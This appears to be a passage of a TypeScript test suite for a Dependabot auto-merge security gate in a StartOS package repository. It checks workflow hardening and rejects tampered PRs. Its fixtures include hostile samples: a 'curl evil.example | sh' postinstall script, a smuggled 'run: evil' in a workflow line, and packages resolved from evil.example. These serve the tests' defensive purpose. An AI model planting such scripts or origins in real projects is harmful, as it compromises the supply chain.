import { test } from 'node:test'
import assert from 'node:assert/strict'
import { execFileSync } from 'node:child_process'
import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import yaml from 'yaml'
import {
  ALLOWED_AUTO_MERGE_FILES,
  ALLOWED_REPOSITORY,
  COMMENT_MARKER,
  DEPENDABOT_LOGIN,
  evaluateDependabotPr,
  parseSemverMajor,
  STARTOS_COMPANION_PACKAGES,
} from '../scripts/check-dependabot-pr.mjs'

const REPO_ROOT = process.cwd()

function loadBaseFixtures() {
  const basePackageJson = JSON.parse(
    fs.readFileSync(path.join(REPO_ROOT, 'package.json'), 'utf8'),
  )
  const basePackageLock = JSON.parse(
    fs.readFileSync(path.join(REPO_ROOT, 'package-lock.json'), 'utf8'),
  )
  const baseBuildYml = fs.readFileSync(
    path.join(REPO_ROOT, '.github', 'workflows', 'build.yml'),
    'utf8',
  )
  return { basePackageJson, basePackageLock, baseBuildYml }
}

function clone<T>(value: T): T {
  return JSON.parse(JSON.stringify(value))
}

function deriveSdkVersions(basePkg: {
  dependencies?: Record<string, string>
}) {
  const current = String(basePkg.dependencies?.['@start9labs/start-sdk'] ?? '')
  const match = /^(\d+)\.(\d+)\.(\d+)/.exec(current)
  assert.ok(match, `Expected semver @start9labs/start-sdk in package.json, got "${current}"`)
  const major = Number.parseInt(match[1], 10)
  const minor = Number.parseInt(match[2], 10)
  return {
    current,
    major,
    nextMinor: `${major}.${minor + 1}.0`,
    nextMajor: `${major + 1}.0.0`,
  }
}

test('Dependabot Configuration - structured AST validation & StartOS upstream ignores', () => {
  const dependabotPath = path.join(REPO_ROOT, '.github', 'dependabot.yml')
  assert.ok(fs.existsSync(dependabotPath), 'dependabot.yml must exist')

  const parsed = yaml.parse(fs.readFileSync(dependabotPath, 'utf8'))
  assert.strictEqual(parsed.version, 2, 'Dependabot version must be 2')
  assert.ok(Array.isArray(parsed.updates), 'updates must be an array')

  const npmUpdate = parsed.updates.find(
    (u: any) => u['package-ecosystem'] === 'npm',
  )
  assert.ok(npmUpdate, 'npm package-ecosystem update entry must exist')
  assert.strictEqual(npmUpdate.directory, '/')
  assert.ok(npmUpdate.groups, 'npm update entry must define groups')
  assert.ok(
    npmUpdate.groups['startos-packages'],
    'startos-packages group must exist',
  )

  const startosPatterns = npmUpdate.groups['startos-packages'].patterns
  assert.ok(
    Array.isArray(startosPatterns),
    'startos-packages patterns must be an array',
  )
  for (const pkg of STARTOS_COMPANION_PACKAGES) {
    assert.ok(
      startosPatterns.includes(pkg),
      `startos-packages must include ${pkg}`,
    )
  }

  assert.ok(
    !startosPatterns.includes('@start9labs/start-sdk'),
    'SDK majors must not join companion git updates that bypass semver gating',
  )
  const semverGroup = npmUpdate.groups['minor-and-patch']
  assert.deepStrictEqual(semverGroup['update-types'], ['minor', 'patch'])
  assert.ok(semverGroup.patterns.includes('*'))
  assert.ok(
    !semverGroup['exclude-patterns'].includes('@start9labs/start-sdk'),
    'SDK minor and patch updates belong in the semver-gated group',
  )

  const actionsUpdate = parsed.updates.find(
    (u: any) => u['package-ecosystem'] === 'github-actions',
  )
  assert.ok(
    actionsUpdate,
    'github-actions package-ecosystem update entry must exist',
  )
  assert.ok(
    Array.isArray(actionsUpdate.ignore) &&
      actionsUpdate.ignore.some(
        (rule: any) =>
          rule['dependency-name'] === 'Start9Labs/start-technologies',
      ) &&
      actionsUpdate.ignore.some(
        (rule: any) =>
          rule['dependency-name'] === 'Start9Labs/start-technologies/*',
      ),
    'github-actions Dependabot entry must ignore Start9Labs/start-technologies and Start9Labs/start-technologies/* so StartOS canonical @master reusable workflows stay untouched',
  )

  for (const entry of parsed.updates) {
    assert.strictEqual(
      entry.cooldown?.['default-days'],
      3,
      `Dependabot entry ${entry['package-ecosystem']} must enforce 3-day cooldown`,
    )
  }
})

test('Build Workflow & .dockerignore - StartOS upstream alignment & supply-chain hardening', () => {
  const buildPath = path.join(REPO_ROOT, '.github', 'workflows', 'build.yml')
  const buildText = fs.readFileSync(buildPath, 'utf8')
  const parsed = yaml.parse(buildText)

  assert.strictEqual(parsed.name, 'Build')
  assert.deepStrictEqual(parsed.permissions, {})
  assert.deepStrictEqual(parsed.on.pull_request.types, [
    'opened',
    'synchronize',
    'reopened',
    'edited',
  ])

  const testJob = parsed.jobs?.test
  const buildJob = parsed.jobs?.build
  assert.ok(testJob, 'test job must exist')
  assert.ok(buildJob, 'build job must exist')

  // Matches Start9-Community/tunnelsats-startos#14: draft PRs must build too
  assert.ok(
    !String(testJob.if ?? '').includes('.draft'),
    'test job must not skip draft PRs (Start9-Community#14)',
  )
  assert.strictEqual(
    buildJob.if,
    undefined,
    'build job must not skip draft PRs (Start9-Community#14)',
  )
  assert.strictEqual(buildJob.needs, 'test')
  assert.strictEqual(
    buildJob.uses,
    'Start9Labs/start-technologies/.github/workflows/build.yml@master',
  )
  assert.strictEqual(
    buildJob.secrets,
    undefined,
    'PR build job must never receive DEV_KEY or other secrets',
  )

  const runSteps = (testJob.steps ?? [])
    .map((s: any) => String(s.run ?? ''))
    .filter(Boolean)
  const installIdx = runSteps.findIndex((r: string) =>
    r.includes('npm ci --ignore-scripts'),
  )
  const tscIdx = runSteps.findIndex((r: string) =>
    r.includes('npx tsc --noEmit'),
  )
  const lintIdx = runSteps.findIndex((r: string) => r.includes('npm run lint'))
  const testIdx = runSteps.findIndex((r: string) =>
    r.includes('npm run test:all'),
  )

  assert.ok(
    installIdx >= 0,
    'test job must install dependencies with `npm ci --ignore-scripts`',
  )
  assert.ok(
    tscIdx > installIdx && lintIdx > tscIdx && testIdx > lintIdx,
    'test job must run tsc and SDK lint fail-fast before npm run test:all',
  )

  // StartOS SDK 5 build-key hygiene: `.startos` must never enter Docker build context
  const dockerignoreLines = fs
    .readFileSync(path.join(REPO_ROOT, '.dockerignore'), 'utf8')
    .split(/\r?\n/)
    .map((line) => line.trim())
  for (const requiredEntry of ['.startos', 'javascript', 'ncc-cache']) {
    assert.ok(
      dockerignoreLines.includes(requiredEntry),
      `.dockerignore must exclude ${requiredEntry} per StartOS package template`,
    )
  }
})

test('Dependabot Auto-Merge Workflow - hardened structure, repo air-gap, and zero script injection', () => {
  const workflowPath = path.join(
    REPO_ROOT,
    '.github',
    'workflows',
    'dependabot-auto-merge.yml',
  )
  const rawYaml = fs.readFileSync(workflowPath, 'utf8')
  const parsed = yaml.parse(rawYaml)

  assert.strictEqual(parsed.name, 'Dependabot Auto-Merge')
  assert.ok(parsed.on.pull_request, 'Must trigger on pull_request')
  assert.strictEqual(
    parsed.on.pull_request_target,
    undefined,
    'Must not use pull_request_target',
  )
  assert.deepStrictEqual(parsed.on.pull_request.branches, ['main'])
  assert.deepStrictEqual(parsed.on.pull_request.types, [
    'opened',
    'synchronize',
    'reopened',
  ])
  assert.deepStrictEqual(parsed.permissions, {})
  assert.strictEqual(
    parsed.concurrency?.group,
    'dependabot-auto-merge-${{ github.event.pull_request.number }}',
    'auto-merge workflow must serialize per PR via concurrency group',
  )
  assert.strictEqual(
    parsed.concurrency?.['cancel-in-progress'],
    true,
    'auto-merge workflow must cancel superseded older runs on the same PR',
  )

  const autoMergeJob = parsed.jobs?.['auto-merge']
  assert.ok(autoMergeJob, 'auto-merge job must exist')
  const jobIf = String(autoMergeJob.if).replace(/\s+/g, ' ').trim()
  assert.ok(
    jobIf.includes(`github.repository == '${ALLOWED_REPOSITORY}'`),
    'auto-merge job must be air-gapped to Tunnelsats/tunnelsats-startos',
  )
  assert.ok(
    jobIf.includes(`github.actor == '${DEPENDABOT_LOGIN}'`),
    'auto-merge job must verify actor is dependabot[bot]',
  )
  assert.ok(
    jobIf.includes(
      `github.event.pull_request.user.login == '${DEPENDABOT_LOGIN}'`,
    ),
    'auto-merge job must verify PR author is dependabot[bot]',
  )
  assert.ok(
    jobIf.includes(
      'github.event.pull_request.head.repo.full_name == github.repository',
    ),
    'auto-merge job must reject external fork PRs',
  )
  assert.strictEqual(autoMergeJob.permissions.contents, 'write')
  assert.strictEqual(autoMergeJob.permissions['pull-requests'], 'write')
  assert.strictEqual(autoMergeJob.permissions.statuses, 'write')

  const steps = autoMergeJob.steps
  assert.ok(Array.isArray(steps), 'Job steps must be an array')

  const baseCheckout = steps.find(
    (s: any) => s.name === 'Checkout trusted base commit',
  )
  const headCheckout = steps.find(
    (s: any) => s.name === 'Checkout PR head commit (read-only data inspection)',
  )
  const gateStep = steps.find((s: any) => s.id === 'gate')
  const approveStep = steps.find(
    (s: any) => s.name === 'Auto-approve eligible Dependabot updates',
  )
  const sentinelStatusStep = steps.find(
    (s: any) => s.name === 'Mark the TunnelSentinel review as not required',
  )
  const mergeStep = steps.find(
    (s: any) =>
      s.name === 'Enable native auto-merge for eligible Dependabot updates',
  )
  const holdStep = steps.find(
    (s: any) =>
      s.name === 'Hold ineligible Dependabot PR for manual & TunnelSentinel review',
  )

  assert.ok(baseCheckout && baseCheckout.with['persist-credentials'] === false)
  assert.strictEqual(
    baseCheckout.with.ref,
    '${{ github.event.pull_request.base.sha }}',
  )
  assert.ok(headCheckout && headCheckout.with['persist-credentials'] === false)
  assert.strictEqual(
    headCheckout.with.ref,
    '${{ github.event.pull_request.head.sha }}',
  )
  assert.ok(gateStep, 'Hardening gate step must exist')
  assert.ok(
    String(gateStep.run).includes('node base/scripts/check-dependabot-pr.mjs'),
    'Hardening gate must execute verifier strictly from trusted base checkout',
  )
  assert.ok(
    !String(gateStep.run).includes('npm ci') &&
      !String(gateStep.run).includes('npm install'),
    'Hardening gate must never run npm install/ci on untrusted PR files',
  )

  // Verify no ${{ ... }} expression is interpolated inside any run: script
  for (const step of steps) {
    if (typeof step.run === 'string') {
      assert.ok(
        !step.run.includes('${{'),
        `Step "${step.name}" must pass GitHub expressions via env:, not inline in run:`,
      )
    }
  }

  const clearHoldStep = steps.find(
    (s: any) => s.name === 'Clear prior hold comment when PR becomes eligible',
  )
  for (const gated of [approveStep, sentinelStatusStep, clearHoldStep, mergeStep]) {
    assert.ok(gated, 'Gated auto-merge step must exist')
    assert.strictEqual(
      String(gated.if).trim(),
      "steps.gate.outputs.eligible == 'true'",
    )
    assert.ok(
      String(gated.run).includes('current_head=$(gh api') &&
        String(gated.run).includes('"$current_head" != "$HEAD_SHA"'),
      `Step "${gated.name}" must verify PR head SHA has not moved before mutating`,
    )
  }

  const clearHoldIdx = steps.findIndex(
    (s: any) => s.name === 'Clear prior hold comment when PR becomes eligible',
  )
  const mergeIdx = steps.findIndex(
    (s: any) =>
      s.name === 'Enable native auto-merge for eligible Dependabot updates',
  )
  const approveIdx = steps.findIndex(
    (s: any) => s.name === 'Auto-approve eligible Dependabot updates',
  )
  const sentinelIdx = steps.findIndex(
    (s: any) => s.name === 'Mark the TunnelSentinel review as not required',
  )
  assert.ok(
    clearHoldIdx >= 0 &&
      mergeIdx > clearHoldIdx &&
      approveIdx > mergeIdx &&
      sentinelIdx > approveIdx,
    'Eligible steps must run in order: Clear prior hold -> Enable auto-merge -> Auto-approve -> Mark TunnelSentinel strictly LAST',
  )

  assert.ok(
    String(approveStep.run).includes('-f commit_id="$HEAD_SHA"'),
    'Approve step must bind review approval atomically to HEAD_SHA',
  )
  assert.ok(
    String(mergeStep.run).includes('--match-head-commit "$HEAD_SHA"'),
    'Auto-merge step must bind enable-auto-merge atomically to HEAD_SHA',
  )

  assert.ok(holdStep, 'Ineligible hold step must exist')
  assert.strictEqual(
    String(holdStep.if).trim(),
    "!cancelled() && (failure() || steps.gate.outcome != 'success' || steps.gate.outputs.eligible != 'true')",
  )
  assert.ok(
    String(holdStep.run).includes('current_head=$(gh api') &&
      String(holdStep.run).includes('"$current_head" != "$HEAD_SHA"'),
    'Hold step must verify PR head SHA has not moved before disarming auto-merge or commenting',
  )
  assert.ok(
    String(holdStep.run).includes('--disable-auto'),
    'Hold step must disarm any stale auto-merge',
  )
  assert.ok(
    String(holdStep.run).includes('"$GATE_OUTCOME" != "success"') &&
      String(holdStep.run).includes('"$GATE_ELIGIBLE" != "false"') &&
      String(holdStep.run).includes('[ ! -s "$comment_file" ]'),
    'Hold step must synthesize an explicit error comment on any earlier or later failure instead of reusing an ELIGIBLE gate message',
  )
})

test('Hardening Gate (real production evaluator) - allows eligible minor/patch, same-major companion, and safe build.yml bumps', () => {
  const { basePackageJson, basePackageLock, baseBuildYml } = loadBaseFixtures()

  // 1. Legitimate same-major companion refresh (mirrors PR #175: 4.1.0 -> 4.1.0)
  const sameMajorLock = clone(basePackageLock)
  sameMajorLock.packages['node_modules/lnd-startos'].resolved =
    'git+ssh://git@github.com/Start9Labs/lnd-startos.git#aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa'
  const companionOk = evaluateDependabotPr({
    repository: ALLOWED_REPOSITORY,
    headRepository: ALLOWED_REPOSITORY,
    actor: DEPENDABOT_LOGIN,
    prAuthor: DEPENDABOT_LOGIN,
    ecosystem: 'npm_and_yarn',
    updateType: 'version-update:semver-major', // Dependabot emits semver-major for all git SHAs
    dependencyNames: 'cln-startos, eclair-startos, lnd-startos',
    changedFiles: ['package-lock.json'],
    basePackageJson,
    headPackageJson: basePackageJson,
    basePackageLock,
    headPackageLock: sameMajorLock,
  })
  assert.strictEqual(companionOk.eligible, true)
  assert.strictEqual(companionOk.category, 'eligible')

  // 2. Legitimate transitive npm patch update (mirrors PR #176: minimatch patch)
  const patchLock = clone(basePackageLock)
  const minimatchKey = Object.keys(patchLock.packages).find((k) =>
    k.endsWith('node_modules/minimatch'),
  )
  assert.ok(minimatchKey)
  patchLock.packages[minimatchKey].resolved =
    'https://registry.npmjs.org/minimatch/-/minimatch-11.0.11.tgz'
  const patchOk = evaluateDependabotPr({
    repository: ALLOWED_REPOSITORY,
    headRepository: ALLOWED_REPOSITORY,
    actor: DEPENDABOT_LOGIN,
    prAuthor: DEPENDABOT_LOGIN,
    ecosystem: 'npm_and_yarn',
    updateType: 'version-update:semver-patch',
    dependencyNames: 'minimatch',
    changedFiles: ['package-lock.json'],
    basePackageJson,
    headPackageJson: basePackageJson,
    basePackageLock,
    headPackageLock: patchLock,
  })
  assert.strictEqual(patchOk.eligible, true)

  // 3. Legitimate SDK minor update within the current major (mirrors PR #167)
  const sdkVersions = deriveSdkVersions(basePackageJson)
  const minorPkg = clone(basePackageJson)
  minorPkg.dependencies['@start9labs/start-sdk'] = sdkVersions.nextMinor
  const minorLock = clone(basePackageLock)
  minorLock.packages['node_modules/@start9labs/start-sdk'].version =
    sdkVersions.nextMinor
  const minorOk = evaluateDependabotPr({
    repository: ALLOWED_REPOSITORY,
    headRepository: ALLOWED_REPOSITORY,
    actor: DEPENDABOT_LOGIN,
    prAuthor: DEPENDABOT_LOGIN,
    ecosystem: 'npm_and_yarn',
    updateType: 'version-update:semver-minor',
    dependencyNames: '@start9labs/start-sdk',
    changedFiles: ['package.json', 'package-lock.json'],
    basePackageJson,
    headPackageJson: minorPkg,
    basePackageLock,
    headPackageLock: minorLock,
  })
  assert.strictEqual(minorOk.eligible, true)

  // 4. Legitimate GitHub Actions minor bump in build.yml preserving StartOS @master
  const updatedBuildYml = baseBuildYml.replace(
    'uses: actions/checkout@v7',
    'uses: actions/checkout@v7.1.0',
  )
  const actionsOk = evaluateDependabotPr({
    repository: ALLOWED_REPOSITORY,
    headRepository: ALLOWED_REPOSITORY,
    actor: DEPENDABOT_LOGIN,
    prAuthor: DEPENDABOT_LOGIN,
    ecosystem: 'github_actions',
    updateType: 'version-update:semver-minor',
    dependencyNames: 'actions/checkout',
    changedFiles: ['.github/workflows/build.yml'],
    baseBuildYml,
    headBuildYml: updatedBuildYml,
  })
  assert.strictEqual(actionsOk.eligible, true)
})

test('Hardening Gate (real production evaluator) - blocks PR #177 cross-major companion jump and PR #178 SDK major bump', () => {
  const { basePackageJson, basePackageLock } = loadBaseFixtures()
  const sdkVersions = deriveSdkVersions(basePackageJson)

  // PR #177 scenario: companion #next commits jump to next SDK major while root pins current major
  const pr177Lock = clone(basePackageLock)
  for (const comp of ['cln-startos', 'eclair-startos', 'lnd-startos']) {
    pr177Lock.packages[`node_modules/${comp}`].dependencies[
      '@start9labs/start-sdk'
    ] = sdkVersions.nextMajor
  }
  const pr177Result = evaluateDependabotPr({
    repository: ALLOWED_REPOSITORY,
    headRepository: ALLOWED_REPOSITORY,
    actor: DEPENDABOT_LOGIN,
    prAuthor: DEPENDABOT_LOGIN,
    ecosystem: 'npm_and_yarn',
    updateType: 'version-update:semver-major',
    dependencyNames: 'cln-startos, eclair-startos, lnd-startos',
    changedFiles: ['package-lock.json'],
    basePackageJson,
    headPackageJson: basePackageJson,
    basePackageLock,
    headPackageLock: pr177Lock,
  })
  assert.strictEqual(pr177Result.eligible, false)
  assert.strictEqual(pr177Result.category, 'sdk-major-mismatch')
  assert.ok(pr177Result.commentBody.includes(COMMENT_MARKER))
  assert.ok(
    pr177Result.reasons.some(
      (r: string) =>
        r.includes(`lnd-startos (${sdkVersions.nextMajor})`) &&
        r.includes(`major ${sdkVersions.major}.x`),
    ),
  )

  // Transitive companion drift: even if only tor-startos jumps to the next SDK major, block it
  const transitiveLock = clone(basePackageLock)
  transitiveLock.packages['node_modules/tor-startos'].dependencies[
    '@start9labs/start-sdk'
  ] = sdkVersions.nextMajor
  const transitiveResult = evaluateDependabotPr({
    repository: ALLOWED_REPOSITORY,
    headRepository: ALLOWED_REPOSITORY,
    actor: DEPENDABOT_LOGIN,
    prAuthor: DEPENDABOT_LOGIN,
    ecosystem: 'npm_and_yarn',
    updateType: 'version-update:semver-major',
    dependencyNames: 'lnd-startos',
    changedFiles: ['package-lock.json'],
    basePackageJson,
    headPackageJson: basePackageJson,
    basePackageLock,
    headPackageLock: transitiveLock,
  })
  assert.strictEqual(transitiveResult.eligible, false)
  assert.strictEqual(transitiveResult.category, 'sdk-major-mismatch')

  // PR #178 scenario: root @start9labs/start-sdk crosses a major boundary
  const pr178Pkg = clone(basePackageJson)
  pr178Pkg.dependencies['@start9labs/start-sdk'] = sdkVersions.nextMajor
  const pr178Lock = clone(basePackageLock)
  pr178Lock.packages['node_modules/@start9labs/start-sdk'].version =
    sdkVersions.nextMajor
  const pr178Result = evaluateDependabotPr({
    repository: ALLOWED_REPOSITORY,
    headRepository: ALLOWED_REPOSITORY,
    actor: DEPENDABOT_LOGIN,
    prAuthor: DEPENDABOT_LOGIN,
    ecosystem: 'npm_and_yarn',
    updateType: 'version-update:semver-major',
    dependencyNames: '@start9labs/start-sdk',
    changedFiles: ['package.json', 'package-lock.json'],
    basePackageJson,
    headPackageJson: pr178Pkg,
    basePackageLock,
    headPackageLock: pr178Lock,
  })
  assert.strictEqual(pr178Result.eligible, false)
  assert.strictEqual(pr178Result.category, 'major-update')

  // Mixed companion + SDK major grouping attempt (Start9-Community#13 regression)
  const mixedResult = evaluateDependabotPr({
    repository: ALLOWED_REPOSITORY,
    headRepository: ALLOWED_REPOSITORY,
    actor: DEPENDABOT_LOGIN,
    prAuthor: DEPENDABOT_LOGIN,
    ecosystem: 'npm_and_yarn',
    updateType: 'version-update:semver-major',
    dependencyNames: '@start9labs/start-sdk, cln-startos',
    changedFiles: ['package.json', 'package-lock.json'],
    basePackageJson,
    headPackageJson: pr178Pkg,
    basePackageLock,
    headPackageLock: pr178Lock,
  })
  assert.strictEqual(mixedResult.eligible, false)
})

test('Hardening Gate (real production evaluator) - enforces StartOS fork air-gap, workflow protections, and supply-chain checks', () => {
  const { basePackageJson, basePackageLock, baseBuildYml } = loadBaseFixtures()

  // 1. Upstream Start9-Community publishing fork MUST be rejected
  const upstreamFork = evaluateDependabotPr({
    repository: 'Start9-Community/tunnelsats-startos',
    headRepository: 'Start9-Community/tunnelsats-startos',
    actor: DEPENDABOT_LOGIN,
    prAuthor: DEPENDABOT_LOGIN,
    ecosystem: 'npm_and_yarn',
    updateType: 'version-update:semver-patch',
    dependencyNames: 'minimatch',
    changedFiles: ['package-lock.json'],
    basePackageJson,
    headPackageJson: basePackageJson,
    basePackageLock,
    headPackageLock: basePackageLock,
  })
  assert.strictEqual(upstreamFork.eligible, false)
  assert.strictEqual(upstreamFork.category, 'wrong-repository')

  // 2. Protected StartOS canonical & privileged workflows MUST NOT auto-merge
  for (const protectedFile of [
    '.github/workflows/dependabot-auto-merge.yml',
    '.github/workflows/tagAndRelease.yml',
    '.github/workflows/release.yml',
    '.github/workflows/syncNext.yml',
    'scripts/check-dependabot-pr.mjs',
  ]) {
    const res = evaluateDependabotPr({
      repository: ALLOWED_REPOSITORY,
      headRepository: ALLOWED_REPOSITORY,
      actor: DEPENDABOT_LOGIN,
      prAuthor: DEPENDABOT_LOGIN,
      ecosystem: 'github_actions',
      updateType: 'version-update:semver-minor',
      dependencyNames: 'actions/checkout',
      changedFiles: [protectedFile],
    })
    assert.strictEqual(res.eligible, false, `${protectedFile} must be blocked`)
    assert.strictEqual(res.category, 'disallowed-files')
  }

  // 3. Rewriting StartOS @master reusable build workflow or injecting DEV_KEY in build.yml MUST be blocked
  const driftedBuild = baseBuildYml.replace(
    'Start9Labs/start-technologies/.github/workflows/build.yml@master',
    'Start9Labs/start-technologies/.github/workflows/build.yml@start-sdk/v5.0.1',
  )
  const driftedRes = evaluateDependabotPr({
    repository: ALLOWED_REPOSITORY,
    headRepository: ALLOWED_REPOSITORY,
    actor: DEPENDABOT_LOGIN,
    prAuthor: DEPENDABOT_LOGIN,
    ecosystem: 'github_actions',
    updateType: 'version-update:semver-minor',
    dependencyNames: 'actions/checkout',
    changedFiles: ['.github/workflows/build.yml'],
    baseBuildYml,
    headBuildYml: driftedBuild,
  })
  assert.strictEqual(driftedRes.eligible, false)
  assert.strictEqual(driftedRes.category, 'workflow-diff-rejected')

  const tamperedRunBuild = baseBuildYml.replace(
    'run: npm ci --ignore-scripts',
    'run: npm ci',
  )
  const tamperedRunRes = evaluateDependabotPr({
    repository: ALLOWED_REPOSITORY,
    headRepository: ALLOWED_REPOSITORY,
    actor: DEPENDABOT_LOGIN,
    prAuthor: DEPENDABOT_LOGIN,
    ecosystem: 'github_actions',
    updateType: 'version-update:semver-minor',
    dependencyNames: 'actions/checkout',
    changedFiles: ['.github/workflows/build.yml'],
    baseBuildYml,
    headBuildYml: tamperedRunBuild,
  })
  assert.strictEqual(tamperedRunRes.eligible, false)

  // Trailing non-comment syntax on a `uses:` line MUST be rejected
  const trailingUsesBuild = baseBuildYml.replace(
    'uses: actions/checkout@v7',
    'uses: actions/checkout@v7, run: evil',
  )
  const trailingUsesRes = evaluateDependabotPr({
    repository: ALLOWED_REPOSITORY,
    headRepository: ALLOWED_REPOSITORY,
    actor: DEPENDABOT_LOGIN,
    prAuthor: DEPENDABOT_LOGIN,
    ecosystem: 'github_actions',
    updateType: 'version-update:semver-minor',
    dependencyNames: 'actions/checkout',
    changedFiles: ['.github/workflows/build.yml'],
    baseBuildYml,
    headBuildYml: trailingUsesBuild,
  })
  assert.strictEqual(trailingUsesRes.eligible, false)
  assert.strictEqual(trailingUsesRes.category, 'workflow-diff-rejected')

  // 4. package.json scripts/overrides tampering MUST be blocked
  const tamperedPkg = clone(basePackageJson)
  tamperedPkg.scripts.postinstall = 'curl evil.example | sh'
  const tamperedPkgRes = evaluateDependabotPr({
    repository: ALLOWED_REPOSITORY,
    headRepository: ALLOWED_REPOSITORY,
    actor: DEPENDABOT_LOGIN,
    prAuthor: DEPENDABOT_LOGIN,
    ecosystem: 'npm_and_yarn',
    updateType: 'version-update:semver-patch',
    dependencyNames: 'yaml',
    changedFiles: ['package.json', 'package-lock.json'],
    basePackageJson,
    headPackageJson: tamperedPkg,
    basePackageLock,
    headPackageLock: basePackageLock,
  })
  assert.strictEqual(tamperedPkgRes.eligible, false)
  assert.strictEqual(tamperedPkgRes.category, 'package-json-tampering')

  // 5. Dual hoisted SDK copy, untrusted registry URL, and new hasInstallScript package MUST be blocked
  const sdkVersions = deriveSdkVersions(basePackageJson)
  const dualSdkLock = clone(basePackageLock)
  dualSdkLock.packages['node_modules/lnd-startos/node_modules/@start9labs/start-sdk'] = {
    version: sdkVersions.current,
    resolved: `https://registry.npmjs.org/@start9labs/start-sdk/-/start-sdk-${sdkVersions.current}.tgz`,
  }
  assert.strictEqual(
    evaluateDependabotPr({
      repository: ALLOWED_REPOSITORY,
      headRepository: ALLOWED_REPOSITORY,
      actor: DEPENDABOT_LOGIN,
      prAuthor: DEPENDABOT_LOGIN,
      ecosystem: 'npm_and_yarn',
      updateType: 'version-update:semver-patch',
      dependencyNames: 'minimatch',
      changedFiles: ['package-lock.json'],
      basePackageJson,
      headPackageJson: basePackageJson,
      basePackageLock,
      headPackageLock: dualSdkLock,
    }).eligible,
    false,
  )

  const evilOriginLock = clone(basePackageLock)
  evilOriginLock.packages['node_modules/evil-pkg'] = {
    version: '1.0.0',
    resolved: 'https://evil.example/evil-pkg-1.0.0.tgz',
  }
  const evilOriginRes = evaluateDependabotPr({
    repository: ALLOWED_REPOSITORY,
    headRepository: ALLOWED_REPOSITORY,
    actor: DEPENDABOT_LOGIN,
    prAuthor: DEPENDABOT_LOGIN,
    ecosystem: 'npm_and_yarn',
    updateType: 'version-update:semver-patch',
    dependencyNames: 'minimatch',
    changedFiles: ['package-lock.json'],
    basePackageJson,
    headPackageJson: basePackageJson,
    basePackageLock,
    headPackageLock: evilOriginLock,
  })
  assert.strictEqual(evilOriginRes.eligible, false)
  assert.strictEqual(evilOriginRes.category, 'untrusted-origin')

  const newInstallLock = clone(basePackageLock)
  newInstallLock.packages['node_modules/sneaky-postinstall'] = {
    version: '1.0.0',
    resolved: 'https://registry.npmjs.org/sneaky-postinstall/-/sneaky-postinstall-1.0.0.tgz',
    hasInstallScript: true,
  }
  const newInstallRes = evaluateDependabotPr({
    repository: ALLOWED_REPOSITORY,
    headRepository: ALLOWED_REPOSITORY,
    actor: DEPENDABOT_LOGIN,
    prAuthor: DEPENDABOT_LOGIN,
    ecosystem: 'npm_and_yarn',
    updateType: 'version-update:semver-patch',
    dependencyNames: 'minimatch',
    changedFiles: ['package-lock.json'],
    basePackageJson,
    headPackageJson: basePackageJson,
    basePackageLock,
    headPackageLock: newInstallLock,
  })
  assert.strictEqual(newInstallRes.eligible, false)
  assert.strictEqual(newInstallRes.category, 'new-install-script')

  // 5b. Stale lockfile-only PR evaluated against an upgraded next-major basePackageJson MUST fail closed
  const upgradedBasePkg = clone(basePackageJson)
  upgradedBasePkg.dependencies['@start9labs/start-sdk'] = sdkVersions.nextMajor
  const staleLockOnlyRes = evaluateDependabotPr({
    repository: ALLOWED_REPOSITORY,
    headRepository: ALLOWED_REPOSITORY,
    actor: DEPENDABOT_LOGIN,
    prAuthor: DEPENDABOT_LOGIN,
    ecosystem: 'npm_and_yarn',
    updateType: 'version-update:semver-patch',
    dependencyNames: 'minimatch',
    changedFiles: ['package-lock.json'],
    basePackageJson: upgradedBasePkg,
    headPackageJson: basePackageJson,
    basePackageLock,
    headPackageLock: basePackageLock,
  })
  assert.strictEqual(staleLockOnlyRes.eligible, false)
  assert.strictEqual(staleLockOnlyRes.category, 'lockfile-invalid')

  // Deleted package.json MUST fail closed (never fall back to basePackageJson)
  const deletedPkgRes = evaluateDependabotPr({
    repository: ALLOWED_REPOSITORY,
    headRepository: ALLOWED_REPOSITORY,
    actor: DEPENDABOT_LOGIN,
    prAuthor: DEPENDABOT_LOGIN,
    ecosystem: 'npm_and_yarn',
    updateType: 'version-update:semver-patch',
    dependencyNames: 'yaml',
    changedFiles: ['package.json', 'package-lock.json'],
    basePackageJson,
    headPackageJson: null,
    basePackageLock,
    headPackageLock: basePackageLock,
  })
  assert.strictEqual(deletedPkgRes.eligible, false)

  // 5c. inBundle / link bypass protections
  const bundledEvilOriginLock = clone(basePackageLock)
  bundledEvilOriginLock.packages['node_modules/bundled-evil'] = {
    version: '1.0.0',
    inBundle: true,
    resolved: 'https://evil.example/bundled-evil-1.0.0.tgz',
  }
  const bundledEvilOriginRes = evaluateDependabotPr({
    repository: ALLOWED_REPOSITORY,
    headRepository: ALLOWED_REPOSITORY,
    actor: DEPENDABOT_LOGIN,
    prAuthor: DEPENDABOT_LOGIN,
    ecosystem: 'npm_and_yarn',
    updateType: 'version-update:semver-patch',
    dependencyNames: 'minimatch',
    changedFiles: ['package-lock.json'],
    basePackageJson,
    headPackageJson: basePackageJson,
    basePackageLock,
    headPackageLock: bundledEvilOriginLock,
  })
  assert.strictEqual(bundledEvilOriginRes.eligible, false)
  assert.strictEqual(bundledEvilOriginRes.category, 'untrusted-origin')

  const bundledInstallLock = clone(basePackageLock)
  bundledInstallLock.packages['node_modules/bundled-install'] = {
    version: '1.0.0',
    inBundle: true,
    hasInstallScript: true,
  }
  const bundledInstallRes = evaluateDependabotPr({
    repository: ALLOWED_REPOSITORY,
    headRepository: ALLOWED_REPOSITORY,
    actor: DEPENDABOT_LOGIN,
    prAuthor: DEPENDABOT_LOGIN,
    ecosystem: 'npm_and_yarn',
    updateType: 'version-update:semver-patch',
    dependencyNames: 'minimatch',
    changedFiles: ['package-lock.json'],
    basePackageJson,
    headPackageJson: basePackageJson,
    basePackageLock,
    headPackageLock: bundledInstallLock,
  })
  assert.strictEqual(bundledInstallRes.eligible, false)
  assert.strictEqual(bundledInstallRes.category, 'new-install-script')

  const benignBundledLock = clone(basePackageLock)
  benignBundledLock.packages['node_modules/benign-bundled'] = {
    version: '1.0.0',
    inBundle: true,
  }
  assert.strictEqual(
    evaluateDependabotPr({
      repository: ALLOWED_REPOSITORY,
      headRepository: ALLOWED_REPOSITORY,
      actor: DEPENDABOT_LOGIN,
      prAuthor: DEPENDABOT_LOGIN,
      ecosystem: 'npm_and_yarn',
      updateType: 'version-update:semver-patch',
      dependencyNames: 'minimatch',
      changedFiles: ['package-lock.json'],
      basePackageJson,
